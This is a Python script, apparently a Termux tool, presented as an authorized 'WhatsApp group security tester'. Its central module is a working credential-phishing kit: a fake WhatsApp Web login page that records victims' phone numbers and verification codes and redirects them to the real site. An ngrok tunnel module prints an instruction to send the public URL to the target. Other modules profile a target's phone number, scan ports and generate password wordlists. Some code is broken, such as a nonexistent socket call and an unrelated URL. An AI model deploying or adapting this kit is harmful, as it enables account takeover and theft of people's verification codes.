#!/usr/bin/env python3
"""
WhatsApp Group Security Testing Tool — Termux Compatible
Hanya untuk penggunaan dengan izin resmi dan otorisasi sah.
"""

import os
import sys
import json
import time
import base64
import hashlib
import requests
import socket
import subprocess
import argparse
from datetime import datetime
from urllib.parse import urlparse, quote

# ============================================================
# KONFIGURASI WARNA (Termux compatible)
# ============================================================
class Warna:
    HIJAU = '\033[92m'
    MERAH = '\033[91m'
    KUNING = '\033[93m'
    BIRU = '\033[94m'
    UNGU = '\033[95m'
    CYAN = '\033[96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

def cetak_banner():
    os.system('clear' if os.name == 'posix' else 'cls')
    banner = f"""
{Warna.BIRU}{Warna.BOLD}
╔══════════════════════════════════════════════════╗
║        WHATSAPP GROUP SECURITY TESTER           ║
║         WhatsApp Group Pentest Suite            ║
║           [ Termux Edition v2.0 ]               ║
╚══════════════════════════════════════════════════╝
{Warna.RESET}
{Warna.KUNING}[!] Otorisasi: Hanya untuk testing dengan izin resmi{Warna.RESET}
{Warna.KUNING}[!] Tanggal: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{Warna.RESET}
    """
    print(banner)

# ============================================================
# MODUL 1: PHISHING SERVER (Local + Ngrok)
# ============================================================
class PhishingServer:
    """Simulasi halaman login WhatsApp Web untuk testing awareness"""
    
    PHISHING_PAGE = """<!DOCTYPE html>
<html>
<head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>WhatsApp Web</title>
<style>
body{{font-family:Arial;text-align:center;background:#f0f0f0;margin-top:50px}}
.card{{background:white;padding:30px;border-radius:10px;width:350px;margin:auto;box-shadow:0 4px 8px rgba(0,0,0,0.2)}}
input{{width:90%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:5px}}
button{{background:#25D366;color:white;padding:14px;width:95%;border:none;border-radius:5px;font-size:16px}}
img{{width:60px;margin-bottom:10px}}
</style></head>
<body>
<div class="card">
<img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='%2325D366'><path d='M17.472 14.382c-.297-.149-1.758-.867-2.03-.967-.273-.099-.471-.148-.67.15-.197.297-.767.966-.94 1.164-.173.199-.347.223-.644.075-.297-.15-1.255-.463-2.39-1.475-.883-.788-1.48-1.761-1.653-2.059-.173-.297-.018-.458.13-.606.134-.133.298-.347.446-.52.149-.174.198-.298.298-.497.099-.198.05-.371-.025-.52-.075-.149-.669-1.612-.916-2.207-.242-.579-.487-.5-.669-.51-.173-.008-.371-.01-.57-.01-.198 0-.52.074-.792.372-.272.297-1.04 1.016-1.04 2.479 0 1.462 1.065 2.875 1.213 3.074.149.198 2.096 3.2 5.077 4.487.709.306 1.262.489 1.694.625.712.227 1.36.195 1.871.118.571-.085 1.758-.719 2.006-1.413.248-.694.248-1.289.173-1.413-.074-.124-.272-.198-.57-.347m-5.421 7.403h-.004a9.87 9.87 0 01-5.031-1.378l-.361-.214-3.741.982.998-3.648-.235-.374a9.86 9.86 0 01-1.51-5.26c.001-5.45 4.436-9.884 9.888-9.884 2.64 0 5.122 1.03 6.988 2.898a9.825 9.825 0 012.893 6.994c-.003 5.45-4.437 9.884-9.885 9.884m8.413-18.297A11.815 11.815 0 0012.05 0C5.495 0 .16 5.335.157 11.892c0 2.096.547 4.142 1.588 5.945L.057 24l6.305-1.654a11.882 11.882 0 005.683 1.448h.005c6.554 0 11.89-5.335 11.893-11.893a11.821 11.821 0 00-3.48-8.413z'/></svg>" alt="WA">
<h2>WhatsApp Web</h2>
<p style="color:#666;font-size:14px">Untuk menggunakan WhatsApp Web, scan QR code di aplikasi WhatsApp Anda.</p>
<p style="color:#666;font-size:14px">Atau login menggunakan nomor telepon:</p>
<form method="POST" action="/login">
<input type="text" name="phone" placeholder="Nomor telepon (contoh: 62812xxxx)" required>
<input type="password" name="password" placeholder="Kode verifikasi" required>
<button type="submit">Verifikasi & Login</button>
</form>
<p style="font-size:12px;color:#999;margin-top:15px">Tersimpan dengan aman menggunakan enkripsi end-to-end</p>
</div>
</body></html>"""

    def __init__(self, port=8080):
        self.port = port
        self.server = None
        self.credential_file = f"credentials_{int(time.time())}.txt"

    def handle_request(self, client_socket):
        try:
            request = client_socket.recv(4096).decode('utf-8', errors='ignore')
            
            if 'POST /login' in request:
                # Ekstrak data login
                body = request.split('\r\n\r\n')[-1]
                params = {}
                for pair in body.split('&'):
                    if '=' in pair:
                        k, v = pair.split('=', 1)
                        params[k] = requests.utils.unquote(v)
                
                # Simpan credential
                with open(self.credential_file, 'a') as f:
                    f.write(f"[{datetime.now()}] Phone: {params.get('phone','?')} | Code: {params.get('password','?')}\n")
                
                print(f"{Warna.MERAH}[!] KREDENSIAL TERKIRIM!{Warna.RESET}")
                print(f"    Phone: {params.get('phone','?')}")
                print(f"    Code:  {params.get('password','?')}")
                print(f"    Tersimpan di: {self.credential_file}")
                
                # Redirect ke WhatsApp asli
                response = "HTTP/1.1 302 Found\r\nLocation: https://web.whatsapp.com\r\n\r\n"
            else:
                # Kirim halaman phishing
                response = f"HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n\r\n{self.PHISHING_PAGE}"
            
            client_socket.send(response.encode())
        except:
            pass
        finally:
            client_socket.close()

    def start(self):
        """Start server HTTP"""
        print(f"\n{Warna.CYAN}[*] Memulai server phishing di port {self.port}...{Warna.RESET}")
        print(f"{Warna.KUNING}[*] Halaman tersedia di: http://localhost:{self.port}{Warna.RESET}")
        
        import socket as sock
        self.server = sock.socket(sock.AF_INET, sock.SOCK_STREAM)
        self.server.setsockopt(sock.SOL_SOCKET, sock.SO_REUSEADDR, 1)
        self.server.bind(('0.0.0.0', self.port))
        self.server.listen(5)
        print(f"{Warna.HIJAU}[+] Server berjalan. Tekan Ctrl+C untuk berhenti.{Warna.RESET}")
        
        try:
            while True:
                client, addr = self.server.accept()
                print(f"\n{Warna.BIRU}[*] Koneksi dari: {addr[0]}:{addr[1]}{Warna.RESET}")
                from threading import Thread
                Thread(target=self.handle_request, args=(client,)).start()
        except KeyboardInterrupt:
            print(f"\n{Warna.KUNING}[!] Server dihentikan.{Warna.RESET}")
            self.server.close()

# ============================================================
# MODUL 2: OSINT — PENCARIAN INFORMASI PUBLIK
# ============================================================
class WhatsAppOSINT:
    """Mengumpulkan informasi publik dari nomor WhatsApp"""
    
    def __init__(self, nomor, negara="62"):
        self.nomor = nomor
        self.negara = negara
        self.format_nomor = f"{negara}{nomor}" if not nomor.startswith(negara) else nomor
        self.hasil = {}

    def cek_whatsapp_api(self):
        """Cek apakah nomor terdaftar di WhatsApp via API publik"""
        print(f"{Warna.BIRU}[*] Mengecek nomor {self.format_nomor} di WhatsApp...{Warna.RESET}")
        try:
            # WhatsApp Business API check — endpoint publik
            url = f"https://wa.me/{self.format_nomor}"
            resp = requests.head(url, timeout=10, allow_redirects=True)
            if resp.status_code == 200:
                self.hasil['whatsapp_terdaftar'] = True
                print(f"{Warna.HIJAU}[+] Nomor terdaftar di WhatsApp{Warna.RESET}")
            else:
                self.hasil['whatsapp_terdaftar'] = False
                print(f"{Warna.MERAH}[-] Nomor tidak terdaftar{Warna.RESET}")
        except:
            self.hasil['whatsapp_terdaftar'] = 'Gagal dicek'

    def cek_foto_profil(self):
        """Coba dapatkan foto profil via API publik"""
        print(f"{Warna.BIRU}[*] Mencari foto profil...{Warna.RESET}")
        try:
            # WhatsApp API untuk avatar (public — limited)
            url = f"https://profile.intra.42.fr/users/{self.format_nomor}/image"
            # Beberapa API publik untuk WhatsApp avatar
            apis = [
                f"https://whatsapp.com/{self.format_nomor}/avatar",
                f"https://api.whatsapp.com/send/?phone={self.format_nomor}"
            ]
            for api in apis:
                try:
                    r = requests.get(api, timeout=5)
                    if r.status_code < 400:
                        self.hasil['foto_profil'] = f"Ada respon dari {api}"
                        print(f"{Warna.HIJAU}[+] Foto profil mungkin tersedia{Warna.RESET}")
                        break
                except:
                    continue
            else:
                self.hasil['foto_profil'] = 'Tidak ditemukan via API publik'
                print(f"{Warna.KUNING}[-] Foto profil tidak ditemukan via API publik{Warna.RESET}")
        except:
            pass

    def cek_nama_bisnis(self):
        """Cek jika nomer terdaftar di WhatsApp Business"""
        print(f"{Warna.BIRU}[*] Mengecek WhatsApp Business...{Warna.RESET}")
        try:
            url = f"https://wa.me/{self.format_nomor}?text=info"
            resp = requests.get(url, timeout=10, headers={'User-Agent': 'Mozilla/5.0'})
            if resp.status_code == 200 and 'business' in resp.text.lower():
                self.hasil['bisnis'] = True
                print(f"{Warna.HIJAU}[+] Terdaftar sebagai akun Bisnis{Warna.RESET}")
            else:
                self.hasil['bisnis'] = False
                print(f"{Warna.KUNING}[-] Akun personal (bukan bisnis){Warna.RESET}")
        except:
            self.hasil['bisnis'] = 'Gagal dicek'

    def cari_grup_terkait(self):
        """Cari grup WhatsApp publik yang terkait dengan nomor"""
        print(f"{Warna.BIRU}[*] Mencari grup publik terkait...{Warna.RESET}")
        try:
            # Cari di search engine
            query = f"chat.whatsapp.com {self.format_nomor}"
            headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36'}
            search_url = f"https://www.google.com/search?q={quote(query)}"
            r = requests.get(search_url, headers=headers, timeout=15)
            
            import re
            links = re.findall(r'chat\.whatsapp\.com/[A-Za-z0-9_-]+', r.text)
            unique_links = list(set(links))[:5]
            
            if unique_links:
                self.hasil['grup_ditemukan'] = unique_links
                print(f"{Warna.HIJAU}[+] Ditemukan {len(unique_links)} link grup:{Warna.RESET}")
                for link in unique_links:
                    print(f"    https://{link}")
            else:
                self.hasil['grup_ditemukan'] = []
                print(f"{Warna.KUNING}[-] Tidak ada grup publik ditemukan{Warna.RESET}")
        except Exception as e:
            self.hasil['grup_ditemukan'] = f'Error: {str(e)}'

    def jalankan_semua(self):
        print(f"\n{Warna.UNGU}{Warna.BOLD}=== OSINT WHATSAPP ==={Warna.RESET}")
        print(f"{Warna.KUNING}Target: {self.format_nomor}{Warna.RESET}\n")
        
        self.cek_whatsapp_api()
        time.sleep(0.5)
        self.cek_foto_profil()
        time.sleep(0.5)
        self.cek_nama_bisnis()
        time.sleep(0.5)
        self.cari_grup_terkait()
        
        return self.hasil

# ============================================================
# MODUL 3: WEB WHATSAPP SESSION ANALYZER
# ============================================================
class WAGroupSecurityAnalyzer:
    """Menganalisis tautan grup WhatsApp untuk celah keamanan"""
    
    def __init__(self, link_grup=""):
        self.link_grup = link_grup
        self.invite_code = ""
        self.hasil_analisis = {}
        
        if link_grup:
            self.invite_code = link_grup.split('/')[-1]

    def analisis_invite_link(self, link=None):
        """Analisis tautan undangan grup"""
        if link:
            self.link_grup = link
            self.invite_code = link.split('/')[-1]
        
        print(f"\n{Warna.BIRU}[*] Menganalisis tautan grup: {self.link_grup}{Warna.RESET}")
        print(f"{Warna.KUNING}[*] Invite code: {self.invite_code}{Warna.RESET}")
        
        hasil = {}
        
        # Analisis 1: Cek apakah invite code valid
        print(f"{Warna.BIRU}[*] Validasi invite code...{Warna.RESET}")
        try:
            url = f"https://web.whatsapp.com/accept?code={self.invite_code}"
            headers = {'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'}
            resp = requests.get(url, headers=headers, timeout=15)
            hasil['status_http'] = resp.status_code
            if resp.status_code == 200:
                print(f"{Warna.HIJAU}[+] Tautan grup aktif dan dapat diakses{Warna.RESET}")
            elif resp.status_code == 404:
                print(f"{Warna.MERAH}[-] Tautan grup tidak valid/kedaluwarsa{Warna.RESET}")
            else:
                print(f"{Warna.KUNING}[?] Status: {resp.status_code}{Warna.RESET}")
        except Exception as e:
            hasil['status_http'] = f'Error: {str(e)}'
            print(f"{Warna.MERAH}[-] Gagal validasi: {e}{Warna.RESET}")

        # Analisis 2: Brute force invite code (hanya 4-6 karakter pertama)
        print(f"\n{Warna.BIRU}[*] Uji kekuatan invite code...{Warna.RESET}")
        panjang = len(self.invite_code) if self.invite_code else 0
        karakter_set = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_-"
        entropi = panjang * 6  # ~6 bit per karakter base64
        hasil['panjang_kode'] = panjang
        hasil['entropi'] = entropi
        
        if panjang < 10:
            print(f"{Warna.MERAH}[-] Kode terlalu pendek ({panjang} chars) — rentan brute-force{Warna.RESET}")
            print(f"{Warna.KUNING}    Entropi hanya ~{entropi} bit (minimal disarankan 60+){Warna.RESET}")
        elif panjang < 15:
            print(f"{Warna.KUNING}[-] Kode cukup ({panjang} chars) — entropi ~{entropi} bit{Warna.RESET}")
        else:
            print(f"{Warna.HIJAU}[+] Kode kuat ({panjang} chars) — entropi ~{entropi} bit{Warna.RESET}")
        
        # Analisis 3: Cek metadata tautan
        print(f"\n{Warna.BIRU}[*] Ekstrak metadata tautan...{Warna.RESET}")
        try:
            r = requests.head(self.link_grup, timeout=10, allow_redirects=True)
            hasil['redirect_chain'] = [str(u) for u in r.history] + [str(r.url)]
            for i, url in enumerate(hasil['redirect_chain']):
                print(f"  {i}. {url}")
        except Exception as e:
            print(f"{Warna.MERAH}[-] Gagal: {e}{Warna.RESET}")
        
        self.hasil_analisis = hasil
        return hasil

    def scan_anggota_otomatis(self):
        """Simulasi enumerasi anggota via API — hanya untuk edukasi"""
        print(f"\n{Warna.KUNING}[!] Enumerasi anggota grup hanya mungkin jika Anda sudah menjadi anggota.{Warna.RESET}")
        print(f"{Warna.KUNING}[!] WhatsApp tidak menyediakan API publik untuk daftar anggota grup.{Warna.RESET}")
        print(f"{Warna.HIJAU}[+] Saran: Setelah bergabung, gunakan WhatsApp Web + scraping.{Warna.RESET}")
        return {"status": "Tidak bisa enumerasi dari luar grup"}

# ============================================================
# MODUL 4: NETWORK SCANNER (Termux Ready)
# ============================================================
class NetworkScanner:
    """Port scanner ringan untuk network sekitar — cek perangkat terdekat"""
    
    def __init__(self, target_ip="192.168.1.1", port_range=100):
        self.target = target_ip
        self.max_port = port_range
        self.ports_terbuka = []

    def scan_port(self, port):
        """Scan satu port"""
        try:
            import socket as sock
            s = sock.sock(sock.AF_INET, sock.SOCK_STREAM)
            s.settimeout(0.5)
            result = s.connect_ex((self.target, port))
            s.close()
            return result == 0
        except:
            return False

    def scan(self):
        print(f"\n{Warna.UNGU}{Warna.BOLD}=== NETWORK SCANNER ==={Warna.RESET}")
        print(f"{Warna.KUNING}Target: {self.target}:1-{self.max_port}{Warna.RESET}")
        print(f"{Warna.KUNING}Mode: SYN scan ringan (TCP connect){Warna.RESET}\n")
        
        terbuka = []
        for port in range(1, self.max_port + 1):
            if self.scan_port(port):
                terbuka.append(port)
                print(f"{Warna.HIJAU}[+] Port {port} TERBUKA{Warna.RESET}")
        
        if not terbuka:
            print(f"{Warna.KUNING}[-] Tidak ada port terbuka (1-{self.max_port}){Warna.RESET}")
        
        # Coba identifikasi service umum
        if terbuka:
            print(f"\n{Warna.BIRU}[*] Port terbuka: {', '.join(map(str, terbuka))}{Warna.RESET}")
            service_map = {80:'HTTP', 443:'HTTPS', 22:'SSH', 21:'FTP', 
                          8080:'HTTP-Proxy', 8443:'HTTPS-Alt', 5060:'SIP'}
            for p in terbuka:
                svc = service_map.get(p, 'Unknown')
                print(f"  {p}/tcp → {svc}")
        
        self.ports_terbuka = terbuka
        return terbuka

# ============================================================
# MODUL 5: PASSWORD & TOKEN ANALYSIS
# ============================================================
class TokenAnalyzer:
    """Menganalisis token/session WhatsApp Web"""
    
    def __init__(self):
        self.hasil = {}

    def decode_jwt_simulasi(self, token):
        """Decode token JWT untuk analisis (simulasi)"""
        print(f"\n{Warna.BIRU}[*] Menganalisis token...{Warna.RESET}")
        try:
            parts = token.split('.')
            if len(parts) == 3:
                # Decode header
                import base64
                header = parts[0] + '=' * (4 - len(parts[0]) % 4)
                payload = parts[1] + '=' * (4 - len(parts[1]) % 4)
                
                try:
                    decoded_header = base64.urlsafe_b64decode(header)
                    decoded_payload = base64.urlsafe_b64decode(payload)
                    print(f"{Warna.HIJAU}[+] Token valid (JWT format){Warna.RESET}")
                    print(f"  Header: {decoded_header}")
                    print(f"  Payload: {decoded_payload}")
                    self.hasil['format'] = 'JWT'
                    self.hasil['header'] = decoded_header.decode()
                    self.hasil['payload'] = decoded_payload.decode()
                except:
                    print(f"{Warna.KUNING}[-] Token format tidak dikenal{Warna.RESET}")
                    self.hasil['format'] = 'Unknown'
            else:
                print(f"{Warna.KUNING}[-] Bukan format JWT (parts: {len(parts)}){Warna.RESET}")
        except:
            print(f"{Warna.MERAH}[-] Gagal decode token{Warna.RESET}")

    def generate_wordlist(self, nama_grup, output_file="wordlist.txt"):
        """Generate wordlist untuk target spesifik"""
        print(f"\n{Warna.BIRU}[*] Generate wordlist untuk '{nama_grup}'...{Warna.RESET}")
        
        kata_dasar = [
            nama_grup.lower(), nama_grup.upper(), nama_grup,
            f"{nama_grup}123", f"{nama_grup}2024", f"{nama_grup}2025",
            f"{nama_grup}1234", f"{nama_grup}12345", f"{nama_grup}admin",
            f"admin{nama_grup}", f"{nama_grup}@2024", f"{nama_grup}@2025",
            "password", "admin123", "12345678", "whatsapp", "wa",
            "grup", "group", "anggota", "member", "admin", "owner",
            base64.b64encode(nama_grup.encode()).decode()[:8],
            hashlib.md5(nama_grup.encode()).hexdigest()[:8]
        ]
        
        with open(output_file, 'w') as f:
            for kata in kata_dasar:
                f.write(kata + '\n')
                # Variasi dengan angka
                for i in range(0, 100):
                    f.write(f"{kata}{i:02d}\n")
        
        total = len(kata_dasar) * 100
        print(f"{Warna.HIJAU}[+] Wordlist tersimpan: {output_file} ({total} entri){Warna.RESET}")
        return total

# ============================================================
# MODUL 6: NGORK TUNNEL (Ekspos lokal ke publik)
# ============================================================
class NgrokTunnel:
    """Mengatur tunnel ngrok untuk expose server lokal"""
    
    @staticmethod
    def cek_ngrok():
        """Cek apakah ngrok terinstall"""
        try:
            result = subprocess.run(['which', 'ngrok'], capture_output=True, text=True)
            return result.returncode == 0
        except:
            return False

    @staticmethod
    def install_ngrok():
        """Install ngrok di Termux"""
        print(f"\n{Warna.BIRU}[*] Menginstall ngrok...{Warna.RESET}")
        try:
            # Download untuk Termux (aarch64)
            url = "https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-arm64.tgz"
            print(f"{Warna.KUNING}[*] Download dari {url}{Warna.RESET}")
            subprocess.run(['wget', url, '-O', '/tmp/ngrok.tgz'], check=True)
            subprocess.run(['tar', '-xzf', '/tmp/ngrok.tgz', '-C', '/data/data/com.termux/files/usr/bin/'], check=True)
            subprocess.run(['chmod', '+x', '/data/data/com.termux/files/usr/bin/ngrok'], check=True)
            print(f"{Warna.HIJAU}[+] Ngrok terinstall!{Warna.RESET}")
            print(f"{Warna.KUNING}[!] Jalankan: ngrok config add-authtoken <TOKEN_ANDA>{Warna.RESET}")
            print(f"{Warna.KUNING}[!] Dapatkan token di: https://dashboard.ngrok.com/auth{Warna.RESET}")
            return True
        except Exception as e:
            print(f"{Warna.MERAH}[-] Gagal install: {e}{Warna.RESET}")
            print(f"{Warna.KUNING}[!] Install manual: pkg install ngrok{Warna.RESET}")
            return False

    @staticmethod
    def start_tunnel(port=8080):
        """Mulai tunnel ngrok"""
        print(f"\n{Warna.BIRU}[*] Memulai tunnel ngrok ke port {port}...{Warna.RESET}")
        try:
            cmd = f"ngrok http {port} --log=stdout"
            process = subprocess.Popen(
                cmd.split(),
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
            time.sleep(2)
            
            # Dapatkan URL publik dari API lokal ngrok
            try:
                r = requests.get("http://localhost:4040/api/tunnels", timeout=5)
                data = r.json()
                for tunnel in data.get('tunnels', []):
                    if tunnel.get('public_url'):
                        print(f"{Warna.HIJAU}[+] Tunnel aktif!{Warna.RESET}")
                        print(f"{Warna.HIJAU}[+] URL publik: {tunnel['public_url']}{Warna.RESET}")
                        print(f"{Warna.KUNING}[!] Kirim URL ini ke target untuk testing{Warna.RESET}")
                        return tunnel['public_url']
            except:
                print(f"{Warna.KUNING}[*] Cek URL di: http://localhost:4040{Warna.RESET}")
            
            return None
        except Exception as e:
            print(f"{Warna.MERAH}[-] Gagal: {e}{Warna.RESET}")
            return None

# ============================================================
# MODUL 7: REPORT GENERATOR
# ============================================================
class ReportGenerator:
    """Generate laporan testing dalam format HTML"""
    
    @staticmethod
    def generate(section, data, filename="report.html"):
        html = f"""<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>WhatsApp Group Security Test Report</title>
<style>
body{{font-family:'Segoe UI',Arial,sans-serif;background:#f5f5f5;margin:0;padding:20px}}
.container{{max-width:800px;margin:auto;background:white;border-radius:10px;padding:30px;box-shadow:0 2px 10px rgba(0,0,0,0.1)}}
h1{{color:#075E54;border-bottom:3px solid #25D366;padding-bottom:10px}}
h2{{color:#128C7E;margin-top:30px}}
.pass{{background:#d4edda;color:#155724;padding:8px 15px;border-radius:5px;margin:5px 0}}
.fail{{background:#f8d7da;color:#721c24;padding:8px 15px;border-radius:5px;margin:5px 0}}
.info{{background:#d1ecf1;color:#0c5460;padding:8px 15px;border-radius:5px;margin:5px 0}}
.warn{{background:#fff3cd;color:#856404;padding:8px 15px;border-radius:5px;margin:5px 0}}
pre{{background:#f8f9fa;padding:15px;border-radius:5px;overflow-x:auto}}
.footer{{margin-top:30px;text-align:center;color:#999;font-size:12px}}
</style>
</head>
<body>
<div class="container">
<h1>🔐 Laporan Pengujian Keamanan Grup WhatsApp</h1>
<p><strong>Tanggal:</strong> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
<p><strong>Tool:</strong> WhatsApp Group Security Tester v2.0 (Termux)</p>
<hr>"""
        
        for s, d in zip(section, data):
            html += f"<h2>{s}</h2><pre>{json.dumps(d, indent=2)}</pre>"
        
        html += """
<div class="footer">
<p>Laporan ini dihasilkan secara otomatis — HackerAI WhatsApp Security Tester</p>
<p><em>Hanya untuk tujuan pengujian keamanan dengan izin resmi</em></p>
</div>
</div>
</body>
</html>"""
        
        with open(filename, 'w') as f:
            f.write(html)
        print(f"{Warna.HIJAU}[+] Laporan tersimpan: {filename}{Warna.RESET}")
        return filename

# ============================================================
# MAIN MENU
# ============================================================
def main():
    cetak_banner()
    
    parser = argparse.ArgumentParser(description='WhatsApp Group Security Testing Tool')
    parser.add_argument('-m', '--mode', choices=['all', 'osint', 'phish', 'scan', 'analyze', 'ngrok'],
                       default='menu', help='Mode operasi')
    parser.add_argument('-n', '--nomor', help='Nomor target (tanpa negara, contoh: 8123456789)')
    parser.add_argument('-g', '--grup', help='Link grup WhatsApp')
    parser.add_argument('-t', '--target', default='192.168.1.1', help='IP target untuk network scan')
    parser.add_argument('-p', '--port', type=int, default=8080, help='Port untuk server')
    parser.add_argument('--wordlist', help='Nama grup untuk generate wordlist')
    
    args = parser.parse_args()
    
    if args.mode == 'menu':
        print(f"\n{Warna.BOLD}PILIH MODE:{Warna.RESET}")
        print(f"  {Warna.CYAN}[1]{Warna.RESET} OSINT — Cari info publik dari nomor WhatsApp")
        print(f"  {Warna.CYAN}[2]{Warna.RESET} Phishing — Server simulasi login WhatsApp Web")
        print(f"  {Warna.CYAN}[3]{Warna.RESET} Analyze — Analisis tautan grup WhatsApp")
        print(f"  {Warna.CYAN}[4]{Warna.RESET} Network — Scan port perangkat target")
        print(f"  {Warna.CYAN}[5]{Warna.RESET} Wordlist — Generate wordlist untuk target grup")
        print(f"  {Warna.CYAN}[6]{Warna.RESET} Ngrok — Install/start tunnel ngrok")
        print(f"  {Warna.CYAN}[7]{Warna.RESET} ALL — Jalankan semua modul")
        print(f"  {Warna.CYAN}[0]{Warna.RESET} Keluar")
        
        pilihan = input(f"\n{Warna.BOLD}Pilih [0-7]: {Warna.RESET}").strip()
        print()
        
        if pilihan == '1':
            nomor = input("Masukkan nomor target (contoh: 8123456789): ").strip()
            osint = WhatsAppOSINT(nomor)
            osint.jalankan_semua()
            
        elif pilihan == '2':
            port = int(input("Port untuk server [8080]: ").strip() or "8080")
            server = PhishingServer(port)
            try:
                server.start()
            except KeyboardInterrupt:
                pass
                
        elif pilihan == '3':
            link = input("Masukkan link grup WhatsApp: ").strip()
            analisis = WAGroupSecurityAnalyzer(link)
            analisis.analisis_invite_link()
            
        elif pilihan == '4':
            target = input("IP target [192.168.1.1]: ").strip() or "192.168.1.1"
            max_port = int(input("Maksimum port [100]: ").strip() or "100")
            scanner = NetworkScanner(target, max_port)
            scanner.scan()
            
        elif pilihan == '5':
            nama = input("Nama grup untuk wordlist: ").strip()
            if nama:
                analyzer = TokenAnalyzer()
                analyzer.generate_wordlist(nama)
                
        elif pilihan == '6':
            print(f"{Warna.BOLD}Pilih:{Warna.RESET}")
            print(f"  [1] Cek & Install ngrok")
            print(f"  [2] Start tunnel")
            sub = input("Pilih [1-2]: ").strip()
            if sub == '1':
                if not NgrokTunnel.cek_ngrok():
                    NgrokTunnel.install_ngrok()
                else:
                    print(f"{Warna.HIJAU}[+] Ngrok sudah terinstall{Warna.RESET}")
            elif sub == '2':
                port = int(input("Port local [8080]: ").strip() or "8080")
                NgrokTunnel.start_tunnel(port)
                
        elif pilihan == '7':
            print(f"{Warna.UNGU}{Warna.BOLD}=== MENJALANKAN SEMUA MODUL ==={Warna.RESET}")
            hasil_keseluruhan = {}
            
            # OSINT
            nomor = input("Nomor target untuk OSINT: ").strip()
            if nomor:
                osint = WhatsAppOSINT(nomor)
                hasil_keseluruhan['OSINT'] = osint.jalankan_semua()
            
            # Group Analysis
            link = input("Link grup untuk analisis (opsional): ").strip()
            if link:
                analisis = WAGroupSecurityAnalyzer(link)
                hasil_keseluruhan['Group_Analysis'] = analisis.analisis_invite_link()
            
            # Network Scan
            target = input("IP untuk network scan (opsional): ").strip()
            if target:
                scanner = NetworkScanner(target, 50)
                hasil_keseluruhan['Network_Scan'] = {'ports': scanner.scan()}
            
            # Generate Report
            if hasil_keseluruhan:
                ReportGenerator.generate(
                    list(hasil_keseluruhan.keys()),
                    list(hasil_keseluruhan.values()),
                    f"wa_security_report_{int(time.time())}.html"
                )
        
        elif pilihan == '0':
            print(f"{Warna.KUNING}[!] Keluar...{Warna.RESET}")
            sys.exit(0)
    
    elif args.mode == 'osint' and args.nomor:
        osint = WhatsAppOSINT(args.nomor)
        osint.jalankan_semua()
        
    elif args.mode == 'phish':
        server = PhishingServer(args.port)
        server.start()
        
    elif args.mode == 'analyze' and args.grup:
        analisis = WAGroupSecurityAnalyzer(args.grup)
        analisis.analisis_invite_link()
        
    elif args.mode == 'scan':
        scanner = NetworkScanner(args.target, 100)
        scanner.scan()
        
    elif args.mode == 'ngrok':
        NgrokTunnel.start_tunnel(args.port)

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Warna.KUNING}[!] Dihentikan oleh user.{Warna.RESET}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Warna.MERAH}[!] Error: {e}{Warna.RESET}")
        sys.exit(1)
